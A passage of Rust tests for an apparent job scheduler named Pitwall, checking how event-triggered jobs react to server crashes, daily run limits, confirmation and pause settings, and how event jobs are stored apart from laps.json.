    assert_eq!(second_at(&core, noon + 33 * MINUTE), ["l-server"]);
    core = restarted(core, root, noon + 34 * MINUTE);
    core.lap_server_crashed(&path, Some(4));
    assert!(second_at(&core, noon + 42 * MINUTE).is_empty());
    assert_eq!(last(&core), Some(Reason::Gap));
    core.lap_server_crashed(&path, Some(5));
    assert_eq!(second_at(&core, noon + 43 * MINUTE), ["l-server"]);

    // The third of three: no more today, said once; tomorrow it runs again.
    core = restarted(core, root, noon + 44 * MINUTE);
    for (key, at) in [(6, 60), (7, 90)] {
        core.lap_server_crashed(&path, Some(key));
        assert!(second_at(&core, noon + at * MINUTE).is_empty());
    }
    assert_eq!(records(&core, "l-server").iter().filter(|run| run.reason == Some(Reason::DayFull)).count(), 1);
    core.lap_server_crashed(&path, Some(8));
    assert_eq!(second_at(&core, noon + 24 * 60 * MINUTE), ["l-server"]);
}

#[test]
fn an_event_runs_no_command_that_asks_first_and_starts_no_held_job() {
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path();
    let core = core_at(root);
    let path = listed(&core, &root.join("paddock"));
    let marker = |name: &str| root.join(format!("{name}.ran"));
    let touch = |name: &str| format!("echo ran > \"{}\"", marker(name).display());
    let migrate = CustomCommand { id: "c-migrate".into(), name: "migrate".into(), command: touch("asks"), confirm: true, ..Default::default() };
    core.set_project_settings(&path, ProjectSettings { commands: vec![migrate], ..Default::default() });
    let on = |id: &str| waiting(id, root, EventKind::Server, Some(&path));

    put(&core, Lap { place: Place::Project { path: path.clone() }, script: Some(Script::Command { id: "c-migrate".into() }), ..on("l-asks") });
    put(&core, Lap { script: script(&touch("held")), review: true, paused: Some(PausedBy::User), ..on("l-held") });
    put(&core, Lap { script: script(&touch("off")), on: false, ..on("l-off") });
    put(&core, Lap { script: script(&touch("plain")), ..on("l-plain") });
    assert!(second_at(&core, now_ms()).is_empty());
    core.lap_server_crashed(&path, Some(1));
    assert_eq!(second_at(&core, now_ms()), ["l-asks", "l-plain"]);
    assert_eq!(records(&core, "l-asks").last().and_then(|run| run.reason), Some(Reason::AskFirst));
    let ran = ["asks", "held", "off", "plain"].map(|name| marker(name).exists());
    assert_eq!(ran, [false, false, false, true]);
}

/// The event jobs have a file of their own: `laps.json`, which an older Pitwall reads and writes,
/// is the same with them and without, and both are one list again when they are read.
#[test]
fn event_jobs_leave_the_laps_file_as_it_was() {
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path();
    let config = root.join("config");
    let core = core_at(root);
    put(&core, job("l-first", root, LapKind::Script));
    put(&core, job("l-last", root, LapKind::Script));
    let before = fs::read_to_string(config.join("laps.json")).unwrap();
    let keys: serde_json::Value = serde_json::from_str(&before).unwrap();
    assert_eq!(keys.as_object().unwrap().keys().collect::<Vec<_>>(), ["v", "laps"]);
    assert!(!config.join("lap-events.json").exists());

    put(&core, waiting("l-event", root, EventKind::Ci, None));
    assert_eq!(fs::read_to_string(config.join("laps.json")).unwrap(), before);
    let ids = |laps: &Laps| laps.laps.iter().map(|lap| lap.id.clone()).collect::<Vec<_>>();
    let order: Vec<String> = ["l-first", "l-event", "l-last"].map(str::to_string).into();
    core.lap_reorder(&order).unwrap();
    assert_eq!(fs::read_to_string(config.join("laps.json")).unwrap(), before);
    assert_eq!(ids(&Laps::load(&config.join("settings.json"), now_ms())), order);
}
